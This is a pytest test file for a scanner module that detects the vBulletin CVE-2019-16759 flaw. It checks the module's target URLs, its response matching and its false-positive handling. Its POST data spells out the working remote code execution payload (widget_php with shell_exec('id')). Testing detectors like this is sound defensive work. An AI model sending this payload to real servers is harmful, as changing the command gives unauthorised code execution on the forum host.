"""Behavioural and regression tests for the vbulletin_cve_2019_16759_vuln module."""

import re
import time
from pathlib import Path

import pytest
import yaml

from nettacker.core.lib.http import response_conditions_matched
from nettacker.core.template import TemplateLoader
from nettacker.core.utils.common import expand_module_steps

MODULE_PATH = (
    Path(__file__).resolve().parents[2]
    / "nettacker"
    / "modules"
    / "vuln"
    / "vbulletin_cve_2019_16759.yaml"
)


@pytest.fixture(scope="module")
def raw_module():
    with open(MODULE_PATH, "r", encoding="utf-8") as handle:
        return yaml.safe_load(handle)


@pytest.fixture(scope="module")
def loaded_module():
    return TemplateLoader(
        "vbulletin_cve_2019_16759_vuln",
        {"target": "example.com", "user_agent": "Nettacker-Test"},
    ).load()


@pytest.fixture(scope="module")
def step(loaded_module):
    return loaded_module["payloads"][0]["steps"][0]


def make_response(status_code, content):
    return {
        "status_code": str(status_code),
        "reason": "OK" if str(status_code) == "200" else "Error",
        "content": content,
        "url": "http://example.com:80/ajax/render/widget_tabbedcontainer_tab_panel",
        "headers": {"Content-Type": "text/html"},
        "responsetime": 0.05,
    }


def test_module_metadata(raw_module):
    info = raw_module["info"]
    assert info["name"] == "vbulletin_cve_2019_16759_vuln"
    assert info["severity"] == 9
    assert {"vuln", "http", "critical_severity", "vbulletin", "cve", "cve2019"} <= set(
        info["profiles"]
    )


def test_expand_module_steps_preserves_post_data_and_urls(loaded_module):
    expanded = expand_module_steps(loaded_module["payloads"])
    sub_steps = expanded[0]["steps"][0]

    assert [s["url"] for s in sub_steps] == [
        "http://example.com:80/ajax/render/widget_tabbedcontainer_tab_panel",
        "http://example.com:443/ajax/render/widget_tabbedcontainer_tab_panel",
        "https://example.com:80/ajax/render/widget_tabbedcontainer_tab_panel",
        "https://example.com:443/ajax/render/widget_tabbedcontainer_tab_panel",
    ]
    for sub_step in sub_steps:
        assert sub_step["method"] == "post"
        assert sub_step["allow_redirects"] is False
        assert sub_step["ssl"] is False
        assert sub_step["data"] == {
            "subWidgets[0][template]": "widget_php",
            "subWidgets[0][config][code]": 'echo shell_exec("id"); exit;',
        }


@pytest.mark.parametrize(
    "body",
    [
        "uid=33(www-data) gid=33(www-data) groups=33(www-data)\n",
        "uid=0(root) gid=0(root) groups=0(root)",
        "uid=48(apache) gid=48(apache) groups=48(apache) context=system_u:system_r:httpd_t:s0",
        "uid=1000(ec2-user) gid=1000(ec2-user)",
        "uid=12345 gid=12345 groups=12345",
        "uid=12345 gid=12345(www-data)",
        "uid=33(www-data) gid=12345",
    ],
)
def test_matches_id_command_output_on_http_200(step, body):
    result = response_conditions_matched(step, make_response(200, body))
    assert result
    assert result["status_code"] == ["200"]
    assert result["content"]


@pytest.mark.parametrize(
    "status_code, body",
    [
        (200, "<html><body>widget</body></html>"),
        (200, "digital signature"),
        (200, '{"gid": "123"}'),
        (200, "gid"),
        (200, "uid=1 gid=x"),
        (200, "myuid=1 gid=1"),
        (200, ""),
        (403, "uid=33(www-data) gid=33(www-data) groups=33(www-data)"),
        (404, "uid=33(www-data) gid=33(www-data) groups=33(www-data)"),
        (500, "uid=33(www-data) gid=33(www-data) groups=33(www-data)"),
        (2000, "uid=33(www-data) gid=33(www-data) groups=33(www-data)"),
        (5200, "uid=33(www-data) gid=33(www-data) groups=33(www-data)"),
    ],
)
def test_rejects_false_positives_and_non_200_responses(step, status_code, body):
    assert response_conditions_matched(step, make_response(status_code, body)) == {}


def test_rejects_missing_or_failed_response(step):
    assert response_conditions_matched(step, {}) == {}
    assert response_conditions_matched(step, None) == {}


def test_hostile_repeated_uid_avoids_quadratic_backtracking(step):
    """Repeated ``uid=1(`` without closing ``)`` must be rejected in linear time."""
    content_regex = re.compile(step["response"]["conditions"]["content"]["regex"])
    body = "uid=1(" * 16000  # 96 KiB
    start = time.perf_counter()
    assert content_regex.findall(body) == []
    assert time.perf_counter() - start < 1.0
